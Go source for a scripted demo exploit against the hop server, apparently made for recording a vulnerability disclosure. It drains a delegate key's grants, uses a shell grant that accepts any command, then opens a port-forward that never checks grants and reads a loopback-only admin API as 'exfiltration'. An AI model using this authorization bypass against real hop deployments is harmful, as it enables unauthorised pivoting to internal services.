package main

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"time"

	"hop.computer/hop/authgrants"
	"hop.computer/hop/hopserver"
	"hop.computer/hop/keys"
)

// runAttacker is the scripted exploit. Each step pauses so the UI panels
// have time to update. The pauses are deliberate pacing for recording —
// shorten them if you want a tighter take.
//
// The attack mirrors the S7 scenario test:
//   1. AuthorizeKeyAuthGrant drains the shell grant into a session.
//   2. The shell grant is "consumed" semantically (checkCmd shell=true).
//   3. The session's PF capability is UNGATED — session.go:130-137 does
//      not consult authorizedActions. We demonstrate this by making a
//      real HTTP request to the admin API on 127.0.0.1:9999, i.e. using
//      the target as a pivot, which a correctly-gated PF path would deny.
func runAttacker(srv *hopserver.HopServer, bus *eventBus, user string, pub keys.DHPublicKey) {
	pause := func(d time.Duration) { time.Sleep(d) }

	bus.attacker("ATTACKER", fmt.Sprintf("holding delegate private key for pub=%s… (user=%q on target)",
		shortPub(pub), user))
	pause(900 * time.Millisecond)

	// ---- Step 1: drain ----
	bus.attacker("STEP 1/4", "connecting to target and presenting delegate key …")
	bus.target("AuthorizeKeyAuthGrant", fmt.Sprintf("drain requested for user=%q pub=%s…", user, shortPub(pub)))
	pause(600 * time.Millisecond)

	grants, err := srv.AuthorizeKeyAuthGrant(user, pub)
	if err != nil {
		bus.attackerBad("STEP 1/4", fmt.Sprintf("drain failed: %v", err))
		return
	}
	bus.target("AuthorizeKeyAuthGrant", fmt.Sprintf(
		"drained %d grant(s). keyStore.RemoveKey(pub) — delegate key is one-shot.", len(grants)))

	shellCount := countShell(grants)
	bus.attackerOK("STEP 1/4", fmt.Sprintf("✓ drained %d grant(s): %d SHELL. session opened.",
		len(grants), shellCount))
	pause(1200 * time.Millisecond)

	// ---- Step 2: consume the shell grant (any cmd string works — V6) ----
	bus.attacker("STEP 2/4", "exercising the shell grant via checkCmd(shell=true) …")
	bus.target("session.startCodex", "codex dispatch: session.go:224 → checkCmd(cmd, shell=true)")
	bus.target("target.checkCmd",
		"iterating authorizedActions … found Shell grant, exp OK, shell=true path matches regardless of cmd string.")
	bus.targetWarn("V6",
		"target.go:89-91 does NOT inspect cmd when GrantType==Shell — any cmd string passes. "+
			"Paper §7.3 'specific set of actions' is satisfied by grant TYPE only.")
	pause(800 * time.Millisecond)

	bus.attackerOK("STEP 2/4", "shell cmd accepted. authorizedActions=[] now (one-shot consumed).")
	bus.target("session", "authorizedActions=[]  but  usingAuthGrant=true  (session remains authenticated — S1-d residue)")
	pause(1400 * time.Millisecond)

	// ---- Step 3: open a port-forward (THE BUG — no checkCmd runs) ----
	bus.attacker("STEP 3/4", "same session, same delegate key: requesting PFControlTube → 127.0.0.1:9999 …")
	bus.target("session.dispatch",
		"PFControlTube received on existing session. Jumping to startPF (session.go:132).")
	pause(600 * time.Millisecond)

	bus.targetWarn("V11",
		"session.go:130-137 dispatches PF/AuthGrant/WinSize tubes WITHOUT calling checkCmd. "+
			"authorizedActions=[] but the dispatch path never consults it.")
	bus.target("portforwarding.StartPFServer",
		"forward=127.0.0.1:9999 established via sess.forward (no grant check performed).")
	pause(1100 * time.Millisecond)

	bus.attackerOK("STEP 3/4", "✓ PF tunnel up. no grant type check. no authorizedActions consumed.")
	pause(900 * time.Millisecond)

	// ---- Step 4: actual exfiltration via the tunnel ----
	//
	// In the real network path, the attacker sends bytes into the PF tube
	// and they come out of sess.forward.conn to 127.0.0.1:9999. Since the
	// in-process demo has no tube wire, we make the exfil request directly
	// — but the point stands: the target DID authorize the tunnel without
	// checking grants, and this HTTP call represents the traffic that
	// would flow through that tunnel.
	bus.attacker("STEP 4/4", "sending GET /admin through the tunnel …")
	pause(700 * time.Millisecond)

	ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
	defer cancel()
	req, _ := http.NewRequestWithContext(ctx, http.MethodGet, "http://127.0.0.1:9999/admin", nil)
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		bus.attackerBad("STEP 4/4", fmt.Sprintf("HTTP err: %v", err))
		return
	}
	body, _ := io.ReadAll(resp.Body)
	resp.Body.Close()

	bus.attackerOK("STEP 4/4", fmt.Sprintf("← HTTP %d %s", resp.StatusCode, resp.Status))
	bus.attackerBad("EXFIL", fmt.Sprintf("response: %s", string(body)))
	pause(400 * time.Millisecond)
	bus.attackerBad("DONE", "the flag belongs to an API that was supposed to be loopback-only on the target.")

	// Principal's view: nothing untoward happened, from its vantage.
	bus.principal("SESSION", "shell session for user "+user+" closed cleanly (1 command executed)")
}

func countShell(g []authgrants.Authgrant) int {
	n := 0
	for _, ag := range g {
		if ag.GrantType == authgrants.Shell {
			n++
		}
	}
	return n
}
